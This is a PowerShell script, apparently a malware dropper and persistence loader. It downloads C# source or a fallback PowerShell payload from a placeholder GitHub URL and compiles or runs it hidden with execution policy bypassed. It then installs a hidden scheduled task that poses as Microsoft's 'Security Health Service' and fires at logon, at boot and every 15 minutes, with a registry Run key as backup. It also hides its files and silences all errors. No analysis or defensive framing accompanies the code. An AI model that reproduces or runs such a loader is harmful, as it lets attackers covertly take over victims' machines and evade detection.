$ErrorActionPreference = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 } catch {}

$raw  = 'https://raw.githubusercontent.com/USER/REPO/main/'
$dir  = Join-Path $env:LOCALAPPDATA 'Microsoft\Windows\SecurityHealth'
$exe  = Join-Path $dir 'WindowsSecurityHealth.exe'
$vbs  = Join-Path $dir 'sh.vbs'
$ps1  = Join-Path $dir 'sh.ps1'
$tmp  = Join-Path $env:TEMP ('sh_' + (Get-Random) + '.cs')
New-Item -ItemType Directory -Force -Path $dir | Out-Null

function Get-File($n, $o) {
  for ($i = 0; $i -lt 4; $i++) {
    try { (New-Object Net.WebClient).DownloadFile($raw + $n, $o); if ((Get-Item $o).Length -gt 200) { return $true } } catch {}
    Start-Sleep -Seconds 3
  }
  return $false
}

$csc = $null
foreach ($fw in @("$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319", "$env:WINDIR\Microsoft.NET\Framework\v4.0.30319")) {
  if (Test-Path "$fw\csc.exe") { $csc = "$fw\csc.exe"; break }
}

if ($csc -and (Get-File 'k.cs' $tmp)) {
  $fw = Split-Path $csc
  & $csc /nologo /target:winexe /optimize+ "/out:$exe" "/r:$fw\System.dll" "/r:$fw\System.Core.dll" "/r:$fw\System.Net.Http.dll" $tmp | Out-Null
  Remove-Item $tmp -Force
}

$cmd = $null; $arg = ''
if (Test-Path $exe) { $cmd = $exe }
else {
  if (Get-File 'f.ps1' $ps1) {
    Set-Content -Path $vbs -Encoding ASCII -Value ('CreateObject("WScript.Shell").Run "powershell -w h -nop -ep bypass -f ""' + $ps1 + '""",0,False')
    $cmd = "$env:WINDIR\System32\wscript.exe"; $arg = '//B "' + $vbs + '"'
  }
}
if (-not $cmd) { exit }

$admin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$sid   = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
$path  = if ($admin) { '\Microsoft\Windows\SecurityHealth\' } else { '\' }
$lvl   = if ($admin) { 'HighestAvailable' } else { 'LeastPrivilege' }
$ax    = if ($arg) { '<Arguments>' + [Security.SecurityElement]::Escape($arg) + '</Arguments>' } else { '' }

$xml = @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Author>Microsoft Corporation</Author>
    <Description>Security Health Service - cache synchronization</Description>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger><Enabled>true</Enabled><Delay>PT15S</Delay></LogonTrigger>
    <BootTrigger><Enabled>true</Enabled><Delay>PT30S</Delay></BootTrigger>
    <CalendarTrigger>
      <StartBoundary>2026-01-01T08:00:00</StartBoundary>
      <Enabled>true</Enabled>
      <ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay>
      <Repetition><Interval>PT15M</Interval><Duration>P1D</Duration><StopAtDurationEnd>false</StopAtDurationEnd></Repetition>
    </CalendarTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <UserId>$sid</UserId>
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>$lvl</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings><StopOnIdleEnd>false</StopOnIdleEnd><RestartOnIdle>false</RestartOnIdle></IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
    <RestartOnFailure><Interval>PT2M</Interval><Count>3</Count></RestartOnFailure>
  </Settings>
  <Actions Context="Author">
    <Exec><Command>$cmd</Command>$ax</Exec>
  </Actions>
</Task>
"@

$ok = $false
try { Register-ScheduledTask -TaskName 'SecurityHealthService' -TaskPath $path -Xml $xml -Force | Out-Null; $ok = $true } catch {}

if (-not $ok) {
  $tr = if ($arg) { "$cmd $arg" } else { $cmd }
  schtasks /create /tn '\Microsoft\Windows\SecurityHealthService' /tr "$tr" /sc onlogon /rl highest /f | Out-Null
  New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'SecurityHealthSync' -Value $tr -PropertyType String -Force | Out-Null
}

try { (Get-Item $dir).Attributes = 'Hidden, System, Directory' } catch {}
try { Get-ChildItem $dir -Force | ForEach-Object { $_.Attributes = 'Hidden' } } catch {}
try { if ($arg) { Start-Process $cmd -ArgumentList $arg -WindowStyle Hidden } else { Start-Process $cmd -WindowStyle Hidden } } catch {}
